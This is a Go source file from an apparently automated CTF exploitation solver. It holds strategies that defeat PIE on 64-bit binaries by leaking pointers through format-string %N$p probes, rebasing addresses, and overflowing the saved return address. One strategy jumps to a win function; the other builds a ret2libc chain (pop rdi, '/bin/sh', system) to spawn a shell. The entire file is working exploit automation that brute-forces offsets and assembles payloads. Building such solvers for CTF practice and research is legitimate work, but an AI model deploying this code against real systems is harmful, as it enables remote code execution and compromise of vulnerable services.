package solve

import (
	"bytes"
	"context"
	"debug/elf"
	"fmt"

	"github.com/MoriartyPuth/PwnProbes/internal/runner"
)

// This file begins Tier 1: solving PIE targets that hand out a leak (roadmap
// §31). The control-flow recipes gate on non-PIE because they need fixed
// addresses; but a PIE binary that discloses one of its own code/data pointers
// (via a format string here) lets the solver recover the image base and rebase
// every address it needs — exactly how ret2libc rebases off a libc leak, now
// applied to the program image. The composed chain establishes the PIE base as
// shared Knowledge (and an intermediate primitive), then consumes it in a
// rebased ret2win.
//
// Like the other composed chain it is ranked expensive, so it never pre-empts a
// cheaper direct recipe; it earns its place only on the PIE-with-leak class the
// recipes cannot reach.

// binarySymbolOffsets maps the target's own function symbols to their image
// offsets, used to fingerprint which symbol a leaked binary pointer belongs to
// and thereby recover the PIE base.
func binarySymbolOffsets(path string) map[string]uint64 {
	f, err := elf.Open(path)
	if err != nil {
		return nil
	}
	defer f.Close()
	out := map[string]uint64{}
	collect := func(syms []elf.Symbol) {
		for _, sy := range syms {
			if elf.ST_TYPE(sy.Info) == elf.STT_FUNC && sy.Value != 0 {
				out[sy.Name] = sy.Value
			}
		}
	}
	if syms, err := f.Symbols(); err == nil {
		collect(syms)
	}
	if syms, err := f.DynamicSymbols(); err == nil {
		collect(syms)
	}
	return out
}

// pieBaseFor establishes the PIE image base from leaked values (fingerprinted
// against the binary's own symbols), or reuses one already in shared Knowledge.
// On first establishment it records the base as Knowledge.PIEBase, an
// intermediate leak finding, and a binary-domain leak primitive, so the chain's
// leak step is first-class evidence the ret2win step consumes.
//
// source is the strategy establishing the base, recorded as the finding's and
// primitive's provenance so a leak is attributed to what actually produced it
// (a format-string leak for the Tier-1 chains, an out-of-bounds read for the
// index chain), not to a single hardcoded name.
func (s *solver) pieBaseFor(leaks []uint64, syms map[string]uint64, source string) (uint64, bool) {
	if s.tc != nil && s.tc.Knowledge.PIEBase != nil {
		return *s.tc.Knowledge.PIEBase, true
	}
	base, ok := resolveBaseFromLeaks(leaks, syms)
	if !ok {
		return 0, false
	}
	if s.tc != nil {
		b := base
		s.tc.Knowledge.PIEBase = &b
		fid := findingID("chain", "pie_base", len(s.tc.Findings))
		s.tc.addFinding(Finding{
			ID:         fid,
			Kind:       FindingLeak,
			Status:     StatusConfirmed,
			Confidence: 1.0,
			Source:     source,
			Evidence:   []Observation{{Type: "pie_base", Value: fmt.Sprintf("%#x", base)}},
		})
		s.tc.addPrimitive(Primitive{
			ID:         primitiveID(s.tc, PrimitiveLeak),
			Kind:       PrimitiveLeak,
			Status:     StatusPrimitiveEstablished,
			Source:     source,
			Domain:     DomainBinary,
			Controlled: true,
			Width:      s.tc.pointerWidth(),
			Repeatable: true,
			Evidence:   []string{fid},
			Note:       "PIE image base established from a leaked binary code/data pointer",
		})
	}
	return base, true
}

// chainLeakPieRet2winStrategy solves a PIE target with a confirmed format string
// and a win function: leak a binary pointer to recover the image base, then
// overflow the saved return address with the rebased win function. Applies only
// to a 64-bit PIE target with a confirmed format string and at least one win
// function; otherwise it skips.
func (s *solver) chainLeakPieRet2winStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["pie"].Status != "enabled" {
		return false, nil
	}
	if !hasFormatString(s.report.Detection) {
		return false, nil
	}
	wins := orderedWinFunctions(bin)
	if len(wins) == 0 {
		return false, nil
	}
	syms := binarySymbolOffsets(s.path)
	if len(syms) == 0 {
		return false, nil
	}
	// A ret gadget offset for movaps re-alignment (rebased per attempt).
	f, err := elf.Open(s.path)
	if err != nil {
		return false, err
	}
	retOff, haveRet := retGadget(f)
	f.Close()

	attempts := 0
	for pos := 1; pos <= maxLeakPos; pos++ {
		for _, off := range leakOffsets() {
			for _, w := range wins {
				for _, align := range []bool{false, true} {
					if align && !haveRet {
						continue
					}
					if err := ctx.Err(); err != nil {
						return false, err
					}
					if attempts >= maxChainAttempt {
						s.report.Limitations = append(s.report.Limitations, "chain_leak_pie_ret2win: exhausted the attempt budget without a leak+ret2win that recovered the flag")
						return false, nil
					}
					attempts++
					done, err := s.leakThenPieRet2win(ctx, pos, off, w.addr, retOff, align, syms)
					if err != nil || done {
						return done, err
					}
				}
			}
		}
	}
	return false, nil
}

// leakThenPieRet2win is one composed attempt: step 1 leaks a binary pointer via a
// format-string trigger and establishes the PIE base; step 2 overflows the saved
// return address with the rebased win function (optionally preceded by a rebased
// ret for stack alignment).
func (s *solver) leakThenPieRet2win(ctx context.Context, pos, off int, winOff, retOff uint64, align bool, syms map[string]uint64) (bool, error) {
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	defer cleanup()
	defer conn.Close()

	pre := conn.RecvUntilIdle(s.idle())
	trigger := []byte(fmt.Sprintf("%%%d$p\n", pos))
	if err := conn.Send(trigger); err != nil {
		return false, nil
	}
	resp := conn.RecvUntilIdle(s.idle())
	base, ok := s.pieBaseFor(parseLeaks(string(resp)), syms, "chain_leak_pie_ret2win")
	if !ok {
		return false, nil
	}
	payload := bytes.Repeat([]byte("A"), off)
	if align {
		payload = append(payload, qword(base+retOff)...)
	}
	payload = append(payload, qword(base+winOff)...)
	if bytes.IndexByte(payload, '\n') >= 0 {
		return false, nil
	}
	line := append(payload, '\n')
	if err := conn.Send(line); err != nil {
		return false, nil
	}
	mid := conn.RecvUntilIdle(s.idle())
	_ = conn.Send([]byte(driveShell))
	post := conn.RecvUntilIdle(s.idle())
	out := string(pre) + string(resp) + string(mid) + string(post)

	input := append(append(append([]byte{}, trigger...), line...), []byte(driveShell)...)
	cands := s.ex.Find(out, input, "chain")
	note := fmt.Sprintf("leak %%%d$p -> pie_base=%#x, ret2win=%#x padding=%d align=%v", pos, base, base+winOff, off, align)
	return s.finalize("chain_leak_pie_ret2win", note, input, runner.Result{Outcome: "session", ExitCode: -1, Stdout: out}, cands), nil
}

// libcGadget returns the file offset of a byte pattern in the libc image, for a
// gadget whose runtime address is libc_base + offset (used so a PIE target's ROP
// uses libc gadgets and needs no binary base).
func libcGadget(libcPath string, pat []byte) (uint64, bool) {
	f, err := elf.Open(libcPath)
	if err != nil {
		return 0, false
	}
	defer f.Close()
	return findGadget(f, pat)
}

// chainLeakPieRet2libcStrategy solves the common PIE-with-leak class: a PIE,
// NX target with a confirmed format string. It leaks a libc address, recovers
// the libc base, and builds a ret2libc chain entirely from libc gadgets
// (pop rdi / system / "/bin/sh") — so it needs no binary base at all. This is the
// reliable PIE path: real stacks leak libc addresses far more often than clean
// binary symbol pointers.
func (s *solver) chainLeakPieRet2libcStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["pie"].Status != "enabled" || bin.Protections["nx"].Status != "enabled" {
		return false, nil
	}
	if !hasFormatString(s.report.Detection) {
		return false, nil
	}
	sysOff, binshOff, ok := s.resolveLibcCached()
	if !ok {
		return false, nil
	}
	syms := s.libcSymbols()
	lp, okp := libcPath(s.path, s.libc)
	if !okp {
		return false, nil
	}
	popRdiOff, okg := libcGadget(lp, []byte{0x5f, 0xc3}) // pop rdi; ret, in libc
	if !okg {
		return false, nil
	}
	retOff, haveRet := libcGadget(lp, []byte{0xc3})

	attempts := 0
	for pos := 1; pos <= maxLeakPos; pos++ {
		for _, off := range leakOffsets() {
			for _, align := range []bool{false, true} {
				if align && !haveRet {
					continue
				}
				if err := ctx.Err(); err != nil {
					return false, err
				}
				if attempts >= maxChainAttempt {
					s.report.Limitations = append(s.report.Limitations, "chain_leak_pie_ret2libc: exhausted the attempt budget without a libc leak + ret2libc that recovered the flag")
					return false, nil
				}
				attempts++
				done, err := s.leakThenPieRet2libc(ctx, pos, off, popRdiOff, retOff, align, sysOff, binshOff, syms)
				if err != nil || done {
					return done, err
				}
			}
		}
	}
	return false, nil
}

// leakThenPieRet2libc is one composed attempt: leak a libc address (step 1,
// establishing the libc base in shared Knowledge), then overflow with a ret2libc
// chain built from rebased libc gadgets (step 2).
func (s *solver) leakThenPieRet2libc(ctx context.Context, pos, off int, popRdiOff, retOff uint64, align bool, sysOff, binshOff uint64, syms map[string]uint64) (bool, error) {
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	defer cleanup()
	defer conn.Close()

	pre := conn.RecvUntilIdle(s.idle())
	trigger := []byte(fmt.Sprintf("%%%d$p\n", pos))
	if err := conn.Send(trigger); err != nil {
		return false, nil
	}
	resp := conn.RecvUntilIdle(s.idle())
	base, ok := s.libcBaseFor(parseLeaks(string(resp)), syms, "chain_leak_pie_ret2libc") // establishes/reuses the libc base
	if !ok {
		return false, nil
	}
	payload := bytes.Repeat([]byte("A"), off)
	payload = append(payload, qword(base+popRdiOff)...)
	payload = append(payload, qword(base+binshOff)...)
	if align {
		payload = append(payload, qword(base+retOff)...)
	}
	payload = append(payload, qword(base+sysOff)...)
	if bytes.IndexByte(payload, '\n') >= 0 {
		return false, nil
	}
	line := append(payload, '\n')
	if err := conn.Send(line); err != nil {
		return false, nil
	}
	mid := conn.RecvUntilIdle(s.idle())
	_ = conn.Send([]byte(driveShell))
	post := conn.RecvUntilIdle(s.idle())
	out := string(pre) + string(resp) + string(mid) + string(post)

	input := append(append(append([]byte{}, trigger...), line...), []byte(driveShell)...)
	cands := s.ex.Find(out, input, "chain")
	note := fmt.Sprintf("leak %%%d$p -> libc_base=%#x, PIE ret2libc padding=%d align=%v", pos, base, off, align)
	return s.finalize("chain_leak_pie_ret2libc", note, input, runner.Result{Outcome: "session", ExitCode: -1, Stdout: out}, cands), nil
}
